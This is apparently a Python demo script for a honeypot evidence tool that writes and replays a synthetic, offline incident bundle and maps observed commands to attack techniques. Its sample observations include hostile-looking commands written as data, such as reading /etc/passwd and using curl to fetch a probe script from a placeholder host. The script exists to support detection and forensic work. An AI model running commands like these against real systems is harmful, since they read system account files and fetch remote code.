"""Offline synthetic incident; no network or shell execution."""

import argparse
import json
from pathlib import Path

from honeymind.evidence import EvidenceEvent, replay, verify_bundle, write_bundle
from honeymind.intelligence.attack_mapper import AttackMapper


def demo(destination):
    mapper = AttackMapper()
    events = []
    for i, (session, protocol, observation) in enumerate(
        [
            ("synthetic-ssh", "ssh", "cat /etc/passwd"),
            ("synthetic-ssh", "ssh", "curl http://example.invalid/probe.sh"),
            ("synthetic-http", "http", "GET /probe.sh"),
            ("synthetic-unrelated", "ssh", "echo hello"),
            ("synthetic-insufficient", "http", "GET /"),
        ]
    ):
        candidates = (
            tuple(m.technique.id for m in mapper.map_command(observation))
            if protocol == "ssh"
            else ()
        )
        events.append(
            EvidenceEvent(
                f"event-{i}",
                session,
                f"2026-01-01T00:00:0{i}Z",
                protocol,
                "observation",
                observation,
                candidates,
                evidence_refs=(f"event-{i}",),
                uncertainty="Synthetic observation; rule matches do not establish intent.",
                correlation_reason="Hypothesis: shared probe.sh path within one second. Review required; not proof of identity."
                if i in (1, 2)
                else "Insufficient evidence for a cross-session link.",
            )
        )
    write_bundle(events, destination)
    return destination


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("destination", type=Path)
    parser.add_argument("--replay", action="store_true")
    args = parser.parse_args()
    if args.replay:
        valid, reason = verify_bundle(args.destination)
        if not valid:
            parser.error(reason)
        events = json.loads((args.destination / "events.json").read_text())
        print(json.dumps(replay(events, AttackMapper().map_command), indent=2))
    else:
        demo(args.destination)
        print("Created synthetic bundle; hash-only integrity, not authenticated.")


if __name__ == "__main__":
    main()
